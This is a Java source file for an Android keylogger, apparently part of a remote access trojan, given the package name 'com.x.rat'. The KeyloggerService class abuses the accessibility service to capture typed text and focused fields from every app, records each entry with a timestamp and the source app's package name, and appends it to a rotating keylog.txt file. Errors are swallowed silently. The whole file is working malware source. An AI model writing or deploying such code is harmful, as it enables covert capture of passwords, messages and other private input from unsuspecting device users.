package com.x.rat;

import android.accessibilityservice.AccessibilityService;
import android.content.Context;
import android.view.accessibility.AccessibilityEvent;
import java.io.File;
import java.io.FileWriter;
import java.text.SimpleDateFormat;
import java.util.Date;

public class KeyloggerService extends AccessibilityService {

    private static final Object LOCK = new Object();
    private long last = 0;

    @Override public void onAccessibilityEvent(AccessibilityEvent e) {
        if (e == null) return;
        int type = e.getEventType();
        if (type != AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED &&
            type != AccessibilityEvent.TYPE_VIEW_FOCUSED) return;

        long now = System.currentTimeMillis();
        if (now - last < 150) return; // throttle
        last = now;

        try {
            CharSequence pkg = e.getPackageName();
            CharSequence text = null;
            java.util.List<CharSequence> txt = e.getText();
            if (txt != null && txt.size() > 0) text = txt.get(0);
            if (text == null || text.length() == 0) return;

            String line = new SimpleDateFormat("MM-dd HH:mm:ss").format(new Date(now))
                + " | " + (pkg == null ? "?" : pkg.toString())
                + " | " + text.toString()
                + "\n";
            append(line);
        } catch (Exception ignored) {}
    }

    private void append(String line) {
        synchronized (LOCK) {
            try {
                File f = new File(getFilesDir(), "keylog.txt");
                if (f.exists() && f.length() > 500_000) {
                    // roll
                    File old = new File(getFilesDir(), "keylog.old.txt");
                    if (old.exists()) old.delete();
                    f.renameTo(old);
                }
                FileWriter w = new FileWriter(f, true);
                w.write(line);
                w.close();
            } catch (Exception ignored) {}
        }
    }

    @Override public void onInterrupt() {}
              }
